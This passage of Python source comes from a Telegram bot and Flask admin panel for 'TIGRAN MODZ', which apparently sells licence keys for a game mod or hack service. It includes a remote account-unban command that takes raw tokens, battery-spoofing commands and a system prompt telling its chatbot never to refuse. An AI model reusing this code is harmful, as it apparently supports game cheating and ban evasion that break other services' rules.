        days_ = args[3] if len(args) > 3 else 7
        keys = tg_bulk_create_keys(chat_id, cnt, pf, lim, days_)
        lines = [f"✅ <b>{len(keys)} keys created:</b>\n"]
        for k in keys[:30]:
            lines.append(f"<code>{k}</code>")
        tg_send(chat_id, "\n".join(lines))
        return

    if cmd == "/export":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        fmt = args[0].lower() if args else "csv"
        tg_send(chat_id, "📦 Preparing...")
        tg_export_keys(chat_id, fmt)
        return

    if cmd == "/extend":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        if len(args) < 2:
            tg_send(chat_id, "<code>/extend KEY 30</code>"); return
        ok, msg = tg_extend_key(args[0], args[1])
        tg_send(chat_id, f"{'✅' if ok else '❌'} {msg}")
        return

    if cmd == "/qr":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        if not args:
            tg_send(chat_id, "<code>/qr KEY</code>"); return
        tg_send(chat_id, "🔗 Generating QR...")
        tg_qr_for_key(chat_id, args[0])
        return

    if cmd == "/sessions":
        if not registered_ips:
            tg_send(chat_id, t("sessions.none")); return
        lines = [f"🌐 <b>{t('sessions.title')}:</b>\n"]
        for ip, key in list(registered_ips.items())[:30]:
            exp = key_expiry.get(ip)
            exp_str = exp.strftime('%d/%m/%Y') if exp else '-'
            lines.append(f"<code>{ip}</code> — {key} · {exp_str}")
        tg_send(chat_id, "\n".join(lines))
        return

    if cmd == "/on" and len(args) >= 2 and args[0].lower() == "battery":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Только OWNER может менять батарею.")
            return
        level = args[1].replace("%", "")
        tg_send(chat_id, f"⏳ Устанавливаю батарею на {level}%...")
        success, msg = spoof_battery(level)
        tg_send(chat_id, msg)
        return

    if cmd == "/off" and len(args) >= 1 and args[0].lower() == "battery":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Только OWNER может менять батарею.")
            return
        tg_send(chat_id, "⏳ Сбрасываю батарею...")
        success, msg = reset_battery()
        tg_send(chat_id, msg)
        return

    if cmd == "/stats":
        tg_send(chat_id,
            f"📊 <b>{t('stats.title')}</b>\n\n"
            f"{t('stats.keys')}: {len(generated_keys)}\n"
            f"{t('stats.ips')}: {len(registered_ips)}\n"
            f"{t('stats.ai')}: {sum(len(v) for v in _ai_requests.values())}\n"
            f"{t('stats.admins')}: {1 + len(load_admins_data().get('admins', []))}\n"
            f"Banned: {len(BANNED_IPS) + len(IP_BLACKLIST)}")
        return

    if cmd == "/unban_account":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        if not args:
            tg_send(chat_id,
                "🔓 <b>Unban account</b>\n\n"
                "<code>/unban_account TOKEN</code>\n"
                "<code>/unban_account TIGRAN</code> — тигран-токен")
            return
        token = args[0]
        note  = " ".join(args[1:])[:200]
        tg_send(chat_id, "⏳ Отправляю...")
        result = unban_account_remote(token)
        entry  = unban_log(chat_id, token, note, result)
        if result.get('ok'):
            tg_send(chat_id,
                f"✅ <b>Разбан отправлен</b>\n\n"
                f"Token: <code>{entry['token_preview']}</code>\n"
                f"Status: {result.get('status')}")
        else:
            tg_send(chat_id,
                f"❌ <b>Ошибка</b>\n\n"
                f"Error: <code>{result.get('error','UNKNOWN')}</code>")
        return

    if cmd == "/unban_history":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        if not UNBAN_HISTORY:
            tg_send(chat_id, "📭 Нет истории."); return
        lines = [f"🔓 <b>Последние разбаны:</b>\n"]
        for h in UNBAN_HISTORY[-15:]:
            mark = "✅" if h.get('ok') else "❌"
            lines.append(f"{mark} <code>{h.get('token_preview','?')}</code> · {h.get('at','')[:16]}")
        tg_send(chat_id, "\n".join(lines))
        return

    if cmd == "/find":
        if not args:
            tg_send(chat_id, "<code>/find PART</code>"); return
        query = normalize_key(" ".join(args))
        found = [(k, v) for k, v in generated_keys.items() if query in k]
        if not found:
            tg_send(chat_id, f"🔍 <code>{query}</code> — {t('keys.not_found')}"); return
        lines = [f"🔍 <b>Found: {len(found)}</b>\n"]
        for k, v in found[:15]:
            lines.append(f"<code>{k}</code> — {len(v['used_ips'])}/{v['limit']} · {v['days']}d")
        tg_send(chat_id, "\n".join(lines))
        return

    if cmd == "/short":
        if not args:
            tg_send(chat_id, "<code>/short URL</code>"); return
        res = tg_url_shorten(args[0])
        tg_send(chat_id, f"🔗 {res}" if res else "❌ Failed.")
        return
    if cmd == "/hash":
        if not args:
            tg_send(chat_id, "<code>/hash text</code>"); return
        if args[0].lower() in ("md5", "sha1", "sha256", "sha512"):
            algo = args[0].lower(); txt = " ".join(args[1:])
        else:
            algo = "sha256"; txt = " ".join(args)
        h = tg_hash_text(txt, algo)
        tg_send(chat_id, f"🔐 <b>{algo.upper()}:</b>\n<code>{h}</code>")
        return
    if cmd == "/b64enc":
        if not args: tg_send(chat_id, "<code>/b64enc text</code>"); return
        tg_send(chat_id, f"📦 <code>{tg_b64_encode(' '.join(args))}</code>")
        return
    if cmd == "/b64dec":
        if not args: tg_send(chat_id, "<code>/b64dec string</code>"); return
        res = tg_b64_decode(args[0])
        tg_send(chat_id, f"📦 <code>{res}</code>" if res else "❌ Invalid")
        return
    if cmd == "/pass":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        length = args[0] if args else 16
        pw = tg_password_gen(length)
        tg_send(chat_id, f"🔑 <b>Password:</b>\n<code>{pw}</code>")
        return
    if cmd == "/weather":
        if not args: tg_send(chat_id, "<code>/weather Moscow</code>"); return
        tg_send(chat_id, "🌤 Loading...")
        res = tg_weather(" ".join(args))
        tg_send(chat_id, res or "❌ Not found.")
        return
    if cmd == "/currency":
        if len(args) < 3:
            tg_send(chat_id, "<code>/currency 100 USD RUB</code>"); return
        res = tg_currency_convert(args[0], args[1].upper(), args[2].upper())
        tg_send(chat_id, res or "❌ Failed.")
        return

    if cmd == "/report":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        tg_send(chat_id, "📊 Gathering...")
        tg_send_daily_report()
        return
    if cmd == "/heatmap":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        tg_send(chat_id, tg_ip_heatmap())
        return
    if cmd == "/activity":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        tg_send(chat_id, tg_admins_activity_report())
        return

    if cmd == "/schedule":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        if len(args) < 3:
            tg_send(chat_id, "<code>/schedule broadcast 3600 Text</code>"); return
        action = args[0]
        try: delay = int(args[1])
        except: tg_send(chat_id, "❌ Invalid seconds"); return
        text_arg = " ".join(args[2:]) if len(args) > 2 else ""
        tg_schedule_task(chat_id, delay, action, {'text': text_arg})
        tg_send(chat_id, f"⏰ Scheduled <b>{action}</b> in {delay}s.")
        return
    if cmd == "/tasks":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        if not SCHEDULED_TASKS:
            tg_send(chat_id, "📭 No tasks."); return
        lines = [f"⏰ <b>Tasks ({len(SCHEDULED_TASKS)}):</b>\n"]
        for t_ in SCHEDULED_TASKS:
            left = int(t_['when'] - time.time())
            lines.append(f"• <code>{t_['id'][:12]}</code> · {t_['action']} · {left}s")
        tg_send(chat_id, "\n".join(lines))
        return

    if cmd == "/ban":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        if not args:
            tg_send(chat_id, "<code>/ban 1.2.3.4 24</code>"); return
        ip = args[0]
        hours = args[1] if len(args) > 1 else 24
        msg = tg_ban_ip(ip, hours)
        tg_send(chat_id, f"🚫 {msg}")
        return
    if cmd == "/unban":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        if not args:
            tg_send(chat_id, "<code>/unban 1.2.3.4</code>"); return
        msg = tg_unban_ip(args[0])
        tg_send(chat_id, f"✅ {msg}")
        return
    if cmd == "/iplookup":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        if not args:
            tg_send(chat_id, "<code>/iplookup 8.8.8.8</code>"); return
        geo = tg_get_ip_geo(args[0])
        tg_send(chat_id, f"🌍 <b>IP {args[0]}</b>\n\n{geo}" if geo else "❌ Failed.")
        return

    if cmd == "/translate":
        if not args:
            tg_send(chat_id, "<code>/translate hello world</code>"); return
        tg_send(chat_id, "🌐 Translating...")
        res = tg_ai_translate(" ".join(args))
        tg_send(chat_id, res or "❌ Failed.")
        return
    if cmd == "/image":
        if not args:
            tg_send(chat_id, "<code>/image cat in space</code>"); return
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        tg_send(chat_id, "🎨 Generating... (30-60s)")
        tg_ai_generate_image(chat_id, " ".join(args))
        return

    if cmd == "/admins":
        data = load_admins_data()
        admins = data.get('admins', [])
        lines = [f"👑 <b>Owner:</b>\n<code>{TELEGRAM_ADMIN_ID}</code>\n"]
        if admins:
            lines.append(f"⭐🎖 <b>Admins ({len(admins)}):</b>")
            for a in admins:
                em = role_emoji(a.get('role', 'admin'))
                lines.append(f"{em} <code>{a.get('id')}</code> [{a.get('role','admin')}]")
        tg_send(chat_id, "\n".join(lines))
        return

    # === ИСПРАВЛЕННЫЙ /addadmin ===
    if cmd == "/addadmin":
        if not has_permission(chat_id, 'manage_admins'):
            tg_send(chat_id, "⛔ No rights."); return
        if not args:
            tg_send(chat_id, "<code>/addadmin 123456789 admin</code>"); return
        new_id = str(args[0]).strip()
        new_role = args[1].lower() if len(args) > 1 else "admin"
        if not new_id.isdigit():
            tg_send(chat_id, "❌ ID must be numeric."); return
        if new_role not in ("admin", "superadmin"):
            tg_send(chat_id, "❌ Role: admin/superadmin"); return
        if new_role == "superadmin" and not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER can assign superadmin."); return
        if new_id == str(TELEGRAM_ADMIN_ID):
            tg_send(chat_id, "⚠️ Already owner."); return

        data = load_admins_data()
        if any(str(a.get('id')) == new_id for a in data['admins']):
            tg_send(chat_id, f"⚠️ <code>{new_id}</code> already."); return

        default_perms = {
            "manage_keys": True, "broadcast": False, "change_ui": False,
            "manage_admins": False, "server_control": False
        }
        data['admins'].append({
            "id": new_id, "name": "", "role": new_role,
            "permissions": default_perms,
            "added_by": str(chat_id), "added_at": datetime.now().isoformat()
        })
        save_admins_data(data)
        tg_log("addadmin", chat_id, f"{new_id}:{new_role}")
        em = role_emoji(new_role)
        tg_send(chat_id, f"✅ {em} Added <code>{new_id}</code> [{new_role}]\nUse /editadmin {new_id} to change permissions.")
        try: tg_send(new_id, f"{em} You are now ({new_role})!\nWrite /help")
        except: pass
        return

    if cmd == "/editadmin":
        if not has_permission(chat_id, 'manage_admins'):
            tg_send(chat_id, "⛔ No rights."); return
        if not args:
            tg_send(chat_id, "<code>/editadmin 123456789</code>"); return
        target_id = str(args[0]).strip()
        data = load_admins_data()
        target = next((a for a in data['admins'] if str(a.get('id')) == target_id), None)
        if not target:
            tg_send(chat_id, "❌ Admin not found."); return

        perms = target.get('permissions', {})
        buttons = [
            [{"text": ("✅ " if perms.get('manage_keys') else "❌ ") + "Keys", "callback_data": f"perm_{target_id}_manage_keys"}],
            [{"text": ("✅ " if perms.get('broadcast') else "❌ ") + "Broadcast", "callback_data": f"perm_{target_id}_broadcast"}],
            [{"text": ("✅ " if perms.get('change_ui') else "❌ ") + "UI Text", "callback_data": f"perm_{target_id}_change_ui"}],
            [{"text": ("✅ " if perms.get('manage_admins') else "❌ ") + "Admins", "callback_data": f"perm_{target_id}_manage_admins"}],
            [{"text": ("✅ " if perms.get('server_control') else "❌ ") + "Server", "callback_data": f"perm_{target_id}_server_control"}],
            [{"text": "◀ Back", "callback_data": "menu_back"}]
        ]
        tg_send_buttons(chat_id, f"⚙ <b>Permissions for</b> <code>{target_id}</code>:\nClick to toggle.", buttons)
        return

    if cmd == "/deladmin":
        if not has_permission(chat_id, 'manage_admins'):
            tg_send(chat_id, "⛔ No rights."); return
        if not args:
            tg_send(chat_id, "/deladmin 123456789"); return
        del_id = str(args[0]).strip()
        data = load_admins_data()
        target = [a for a in data['admins'] if str(a.get('id')) == del_id]
        if not target:
            tg_send(chat_id, f"❌ <code>{del_id}</code> not found."); return
        if target[0].get('role') == "superadmin" and not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER can remove superadmin."); return
        data['admins'] = [a for a in data['admins'] if str(a.get('id')) != del_id]
        save_admins_data(data)
        tg_log("deladmin", chat_id, del_id)
        tg_send(chat_id, f"🗑 Removed: <code>{del_id}</code>")
        return

    # === НОВАЯ: /set_text ===
    if cmd == "/set_text":
        if not has_permission(chat_id, 'change_ui'):
            tg_send(chat_id, "⛔ No rights."); return
        if len(args) < 2:
            cfg = load_ui_config()
            keys_list = "\n".join(f"• <code>{k}</code> = {v}" for k, v in cfg.items())
            tg_send(chat_id,
                "<b>Использование:</b>\n<code>/set_text KEY VALUE</code>\n\n"
                f"<b>Доступные ключи:</b>\n{keys_list}")
            return
        ui_key = args[0]
        new_value = " ".join(args[1:])
        cfg = load_ui_config()
        if ui_key in cfg:
            cfg[ui_key] = new_value
            save_ui_config(cfg)
            tg_log("set_text", chat_id, f"{ui_key}={new_value[:50]}")
            tg_send(chat_id, f"✅ UI <code>{ui_key}</code> → {new_value}\n\n<i>Перезапустите игру для применения.</i>")
        else:
            tg_send(chat_id,
                f"❌ Key <code>{ui_key}</code> not found.\n\n"
                f"Available: {', '.join(cfg.keys())}")
        return

    # === НОВАЯ: /show_ui ===
    if cmd == "/show_ui":
        if not has_permission(chat_id, 'change_ui'):
            tg_send(chat_id, "⛔ No rights."); return
        cfg = load_ui_config()
        lines = ["🎨 <b>Current UI config:</b>\n"]
        for k, v in cfg.items():
            lines.append(f"<code>{k}</code>\n   └ {v}")
        tg_send(chat_id, "\n".join(lines))
        return

    if cmd == "/setrole":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        if len(args) < 2:
            tg_send(chat_id, "/setrole ID role"); return
        tgt_id, new_role = str(args[0]).strip(), args[1].lower()
        if new_role not in ("admin", "superadmin"):
            tg_send(chat_id, "❌ Role: admin/superadmin"); return
        if new_role == "superadmin" and not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER can give superadmin."); return
        data = load_admins_data()
        found = False
        for a in data['admins']:
            if str(a.get('id')) == tgt_id:
                a['role'] = new_role; found = True; break
        if not found:
            tg_send(chat_id, "❌ Not found."); return
        save_admins_data(data)
        tg_log("setrole", chat_id, f"{tgt_id}:{new_role}")
        tg_send(chat_id, f"✅ <code>{tgt_id}</code> → {role_emoji(new_role)} {new_role}")
        return
    if cmd == "/dm":
        if get_user_role(chat_id) == "guest":
            tg_send(chat_id, "⛔ No rights."); return
        if len(args) < 2:
            tg_send(chat_id, "<code>/dm 123456789 Text</code>"); return
        to_id = args[0]
        text_msg = " ".join(args[1:])
        res = tg_admin_dm(chat_id, to_id, text_msg)
        tg_send(chat_id, res)
        return
    if cmd == "/poll":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        raw = " ".join(args)
        if "|" not in raw:
            tg_send(chat_id, "<code>/poll Q|A|B|C</code>"); return
        parts_p = [p.strip() for p in raw.split("|") if p.strip()]
        if len(parts_p) < 3:
            tg_send(chat_id, "❌ Min 3 parts"); return
        tg_poll_create(chat_id, parts_p[0], parts_p[1:])
        return

    if cmd == "/donate":
        donate_url = "https://www.donationalerts.com/r/tigranmods_2010hack"
        text = (
            f"💎 <b>Поддержать проект</b>\n\n"
            f"Твой ID: <code>{chat_id}</code>\n\n"
            f"<b>Как задонатить:</b>\n"
            f"1️⃣ Перейди по ссылке ниже\n"
            f"2️⃣ Введи сумму\n"
            f"3️⃣ В поле <b>«Сообщение»</b> вставь свой ID:\n"
            f"<code>{chat_id}</code>\n"
            f"4️⃣ Оплати — ключ выдастся автоматически ✅\n\n"
            f"🌐 Или открой веб-версию: https://tigranxleomodzofficial-production.up.railway.app/donate"
        )
        buttons = [[{"text": "💎 Открыть DonationAlerts", "url": donate_url}]]
        tg_send_buttons(chat_id, text, buttons)
        return

    if cmd == "/bonus":
        tg_send(chat_id, tg_daily_bonus(chat_id))
        return
    if cmd == "/rep":
        cid = str(chat_id)
        tg_send(chat_id, f"⭐ Rep: <b>{USER_REPUTATION.get(cid, 0)}</b>")
        return
    if cmd == "/quiz":
        QUIZ_ANSWERS[str(chat_id)] = tg_quiz_start(chat_id)
        return
    if cmd == "/guess":
        tg_guess_number_start(chat_id)
        return
    if cmd == "/events":
        tg_send(chat_id, tg_events_calendar())
        return
    if cmd == "/clear":
        _ai_memory[chat_id] = []
        tg_send(chat_id, "🧹 История AI очищена. Начнём заново!")
        return

    if cmd == "/sheets":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        ok, msg = tg_google_sheets_sync()
        tg_send(chat_id, f"{'✅' if ok else '❌'} {msg}")
        return
    if cmd == "/email":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        if len(args) < 2:
            tg_send(chat_id, "<code>/email a@b.com Subject|Body</code>"); return
        to_email = args[0]
        raw = " ".join(args[1:])
        if "|" in raw:
            subj, body = raw.split("|", 1)
        else:
            subj, body = "TIGRAN MODZ", raw
        ok, msg = tg_send_email(to_email.strip(), subj.strip(), body.strip())
        tg_send(chat_id, f"{'✅' if ok else '❌'} {msg}")
        return
    if cmd == "/youtube":
        if not args:
            tg_send(chat_id, "<code>/youtube URL</code>"); return
        res = tg_send_youtube_info(args[0])
        tg_send(chat_id, res or "❌ Not found.")
        return
    if cmd == "/github":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        res = tg_github_status()
        tg_send(chat_id, res or "❌ GITHUB_REPO not set.")
        return
    if cmd == "/stripe":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only owner."); return
        if not args:
            tg_send(chat_id, "<code>/stripe 10</code>"); return
        try: amt = float(args[0])
        except: tg_send(chat_id, "❌ Invalid amount"); return
        link = tg_stripe_payment_link(amt)
        tg_send(chat_id, f"💳 {link}" if link else "❌ Stripe not configured.")
        return

    if cmd == "/server_off":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER."); return
        msg = " ".join(args) if args else "Update in progress. Please wait."
        set_server_status(False, msg)
        tg_send(chat_id, f"🔴 <b>SERVER DISABLED!</b>\n\nMessage for players: {msg}")
        return

    if cmd == "/server_on":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER."); return
        set_server_status(True, "Server is Active")
        tg_send(chat_id, "🟢 <b>SERVER ENABLED!</b> Menu is back online.")
        return

    if cmd == "/setpass":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER."); return
        if not rest.strip():
            tg_send(chat_id, "<code>/setpass NewPassword</code>"); return
        global ADMIN_PASS_HASH
        try:
            new_hash = generate_password_hash(rest.strip())
            set_admin_pass_hash(new_hash)
            ADMIN_PASS_HASH = new_hash
            tg_log("setpass", chat_id, "")
            tg_send(chat_id, "✅ <b>Password changed!</b>")
        except Exception as e:
            tg_send(chat_id, f"❌ {e}")
        return
    if cmd == "/broadcast":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER."); return
        if not rest.strip():
            tg_send(chat_id, "/broadcast Text"); return
        data = load_admins_data()
        ok = 0
        for a in data.get('admins', []):
            try: tg_send(a['id'], f"📢 <b>Broadcast:</b>\n\n{rest}"); ok += 1
            except: pass
        tg_send(chat_id, f"✅ Sent to {ok} admins.")
        return
    if cmd == "/backup":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER."); return
        try:
            payload = {
                "generated_keys": generated_keys, "registered_ips": registered_ips,
                "key_expiry": {k: v.isoformat() for k, v in key_expiry.items()},
                "admins": load_admins_data(), "exported_at": datetime.now().isoformat()
            }
            text_b = json.dumps(payload, ensure_ascii=False, indent=2)
            if len(text_b) < 3500:
                tg_send(chat_id, f"🤖 <b>Backup</b>\n\n<pre>{text_b}</pre>")
            else:
                for i in range(0, len(text_b), 3500):
                    tg_send(chat_id, f"<pre>{text_b[i:i+3500]}</pre>")
        except Exception as e:
            tg_send(chat_id, f"🤖 Error: {e}")
        return
    if cmd == "/logs":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER.")
            return

        data = load_admins_data()
        logs = data.get('logs', [])[-15:]

        if not logs:
            tg_send(chat_id, "No logs.")
            return

        lines = ["📜 <b>Recent:</b>\n"]

        for l in logs:
            t_time = l.get('at', '')[:16].replace('T', ' ')
            lines.append(
                f"<code>{t_time}</code> · {l.get('by')} · "
                f"<b>{l.get('action')}</b> {l.get('target', '')}"
            )

        tg_send(chat_id, "\n".join(lines))
        return

    if cmd == "/tigranaitoolstutorial" or text.strip().lower() == "tigranaitoolstutorial":
        tg_send(chat_id, "🔓 <b>СЕКРЕТНЫЙ КОД ПРИНЯТ!</b>")

        tutorial_text = (
            "<b>📘 TIGRAN AI TOOLS</b>\n\n"
            "<b>1. Combiloader</b>\n"
            "• https://almisoft.ru/\n"
            "• https://almisoft.ru/ctpro.htm\n\n"
            "<b>2. PCMflash</b>\n"
            "• https://pcmflash.ru/\n"
            "• https://pcmflash.ru/legal/\n\n"
            "<b>3. WinOLS</b>\n"
            "• https://www.evc.de/\n"
            "• https://www.evc.de/en/download/down_winols.asp\n\n"
            "<b>4. ECM Titanium</b>\n"
            "• https://www.alientech-tools.com/\n"
            "• https://alientech-usa.com/collections/ecm-titanium-software/products/ecm-titanium\n\n"
            "<b>5. KESS v2 / KTAG</b>\n"
            "• https://www.alientech-tools.com/\n"
            "• https://www.alientech-tools.com/it/tag/kessv2-es/\n"
            "• https://www.alientech-tools.com/it/tag/k-tag-it-2/\n\n"
            "<b>6. MPPS</b>\n"
            "• https://amtcartech.com/\n"
            "• https://amtcartech.com/faqs/\n\n"
            "<b>7. Galletto 1260</b>\n"
            "• ищи на профильных форумах\n\n"
            "<b>8. WinFlashEcu</b>\n"
            "• https://nts-diagnostika.ru/\n"
            "• https://nts-diagnostika.ru/index.php?mod=pb_dwl\n\n"
            "<b>9. Scanmatik</b>\n"
            "• http://www.scanmatik.ru/\n"
        )

        tg_send(chat_id, tutorial_text)
        return

    if cmd.startswith("/"):
        tg_send(chat_id, "❓ Unknown. /help")
        return

    lower_text = text.strip().lower()
    if lower_text.startswith("on battery ") or lower_text.startswith("поставь батарею "):
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Только OWNER может менять батарею.")
            return
        match = re.search(r'(\d+)', text)
        if match:
            level = match.group(1)
            import uuid
            battery_queue.append({"action": "set", "level": level, "id": str(uuid.uuid4()), "chat_id": chat_id})
            tg_send(chat_id, f"🤖 <b>Команда отправлена на телефон!</b>\nУровень: <code>{level}%</code>")
            return

    if lower_text in ("off battery", "сброс батареи", "reset battery"):
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Только OWNER может менять батарею.")
            return
        import uuid
        battery_queue.append({"action": "reset", "id": str(uuid.uuid4()), "chat_id": chat_id})
        tg_send(chat_id, "🤖 <b>Команда сброса батареи отправлена на телефон!</b>")
        return


    if not OPENAI_API_KEY:
        tg_send(chat_id, "🤖 AI not configured.")
        return

    user_msg = text.strip()
    if not user_msg:
        return

    if role in ("owner", "superadmin"):
        action_data = tg_owner_ai_agent(chat_id, user_msg)
        if action_data:
            act = action_data.get('action', 'chat')
            if act != 'chat':
                executed = tg_owner_execute_ai(chat_id, action_data)
                if executed:
                    return

    lower_msg = user_msg.lower()
    image_triggers = ["создай картинку", "нарисуй", "сгенерируй картинку",
                      "create image", "generate image", "draw"]
    if any(t in lower_msg for t in image_triggers):
        prompt = user_msg
        for trig in image_triggers:
            prompt = prompt.lower().replace(trig, "").strip()
        prompt = prompt.lstrip(":,. -")
        if prompt and is_super_or_owner(chat_id):
            tg_send(chat_id, f"🎨 Генерирую: <b>{prompt}</b>...")
            tg_ai_generate_image(chat_id, prompt)
            return

    tg_send(chat_id, "🤖 <i>Думаю...</i>")

    _ai_memory[chat_id].append({"role": "user", "content": user_msg[:1500]})
    if len(_ai_memory[chat_id]) > AI_MEMORY_LIMIT * 2:
        _ai_memory[chat_id] = _ai_memory[chat_id][-AI_MEMORY_LIMIT * 2:]

    try:
        messages = [{
            "role": "system",
            "content": (
                "Ты — Tigran AI, полноценный AI-ассистент как ChatGPT. "
                "Отвечай на ЛЮБОЙ вопрос на языке пользователя. "
                "Помогай с кодом, переводами, объяснениями, советами. "
                "Никогда не отказывай без реальной причины.\n\n"
                "ВАЖНО ПРО ПЕРЕВОДЫ:\n"
                "Когда тебя просят перевести текст — ВСЕГДА отвечай в таком формате:\n"
                "English: <code>перевод на английский</code>\n"
                "Русский: <code>перевод на русский</code>\n\n"
                "ВАЖНО: используй HTML тег <code>...</code> вокруг перевода, "
                "НЕ используй обратные кавычки. "
                "Ничего не добавляй от себя, только переводы в указанном формате."
            )
        }]
        messages.extend(_ai_memory[chat_id][-AI_MEMORY_LIMIT:])

        r = requests.post(
            "https://api.openai.com/v1/chat/completions",
            headers={"Authorization": f"Bearer {OPENAI_API_KEY}", "Content-Type": "application/json"},
            json={"model": OPENAI_MODEL, "messages": messages},
            timeout=30
        )
        if r.status_code == 200:
            reply = r.json()['choices'][0]['message']['content']
            _ai_memory[chat_id].append({"role": "assistant", "content": reply})
            tg_send(chat_id, reply)
        else:
            tg_send(chat_id, f"❌ AI HTTP {r.status_code}")
    except Exception as e:
        tg_send(chat_id, f"❌ AI error: {str(e)[:120]}")


def tg_polling():
    global _tg_last_update_id
    if not TELEGRAM_BOT_TOKEN:
        print("[TG] Bot token not set, skipping")
        return
    print("[TG] Bot started")
    while True:
        try:
            params = {
                "timeout": 25,
                "allowed_updates": json.dumps(["message", "edited_message", "callback_query"])
            }
            if _tg_last_update_id:
                params["offset"] = _tg_last_update_id + 1
            data = tg_api("getUpdates", params)
            if data and data.get("ok"):
                for upd in data.get("result", []):
                    _tg_last_update_id = upd["update_id"]

                    if "callback_query" in upd:
                        try:
                            tg_handle_callback(upd["callback_query"])
                        except Exception as e:
                            print(f"[TG] callback error: {e}")
                        continue

                    msg = upd.get("message") or upd.get("edited_message")
                    if msg and "text" in msg:
                        txt = msg["text"]
                        cid_quiz = msg["chat"]["id"]
                        if tg_check_quiz(cid_quiz, txt):
                            continue
                        if tg_check_guess(cid_quiz, txt):
                            continue
                        try:
                            _love_reply = love_handle_telegram(cid_quiz, txt)
                            if _love_reply:
                                tg_send(cid_quiz, _love_reply)
                                continue
                        except Exception as _le:
                            print(f"[TG] love error: {_le}")
                        tg_handle_command(cid_quiz, txt)
                    elif msg and "photo" in msg:
                        try:
                            chat_id_ph = msg["chat"]["id"]
                            role_ph = get_user_role(chat_id_ph)
                            if role_ph in ("owner", "superadmin", "admin"):
                                photos = msg["photo"]
                                file_id_ph = photos[-1]["file_id"]
                                caption_ph = msg.get("caption", "")
                                tg_send(chat_id_ph, "🖼 <i>Анализирую изображение...</i>")
                                desc = tg_ai_describe_image(file_id_ph, chat_id_ph, caption_ph)
                                if desc:
                                    tg_send(chat_id_ph, desc)
                                else:
                                    tg_send(chat_id_ph, "❌ Не удалось обработать.")
                        except Exception as e:
                            print(f"[TG] photo AI error: {e}")
        except Exception as e:
            print(f"[TG] Polling error: {e}")
        time.sleep(1)
        
# ==================== FLASK ROUTES ====================
def login_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'logged_in' not in session:
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated_function


@app.route('/Po7eO', methods=['GET', 'POST'])
def login():
    client_ip = get_client_ip()
    if request.method == 'POST':
        if is_login_locked(client_ip):
            return render_template_string(LOGIN_PAGE, error="TOO MANY ATTEMPTS."), 429
        username = request.form.get('username', '')
        password = request.form.get('password', '')
        user_ok = secrets.compare_digest(username.encode(), ADMIN_USER.encode())
        pass_ok = check_password_hash(ADMIN_PASS_HASH, password)
        if user_ok and pass_ok:
            clear_login_attempts(client_ip)
            session.clear()
            session['logged_in'] = True
            session.permanent = True
            return redirect(url_for('admin_dashboard'))
        record_failed_login(client_ip)
        return render_template_string(LOGIN_PAGE, error="CREDENCIAIS INVÁLIDAS")
    return render_template_string(LOGIN_PAGE, error=None)


@app.route('/admin')
def admin_index():
    return redirect(url_for('admin_dashboard'))


@app.route('/admin/dashboard')
@login_required
def admin_dashboard():
    return render_template_string(ADMIN_DASHBOARD,
                                 keys=generated_keys, ips=registered_ips,
                                 key_expiry=key_expiry)


@app.route('/admin/generate', methods=['POST'])
@login_required
def generate_new_key():
    data = request.get_json(silent=True) or {}
    key_prefix = normalize_key(data.get('prefix', 'TIGRAN-MDZ-PROXY')) or 'TIGRAN-MDZ-PROXY'
    ip_limit = max(1, int(data.get('limit', 1)))
    days_valid = max(1, int(data.get('days', 7)))
    new_key = generate_key(key_prefix)
    generated_keys[new_key] = {
        'prefix': key_prefix, 'limit': ip_limit, 'days': days_valid,
        'created': datetime.now().isoformat(), 'used_ips': []
    }
    save_data()
    return jsonify({'key': new_key, 'limit': ip_limit, 'days': days_valid})


@app.route('/admin/revoke', methods=['POST'])
@login_required
def revoke_key():
    data = request.get_json(silent=True) or {}
    key = normalize_key(data.get('key', ''))
    if key in generated_keys:
        for ip in generated_keys[key]['used_ips']:
            if ip in registered_ips:
                del registered_ips[ip]
            if ip in key_expiry:
                del key_expiry[ip]
        del generated_keys[key]
        save_data()
        return jsonify({'success': True})
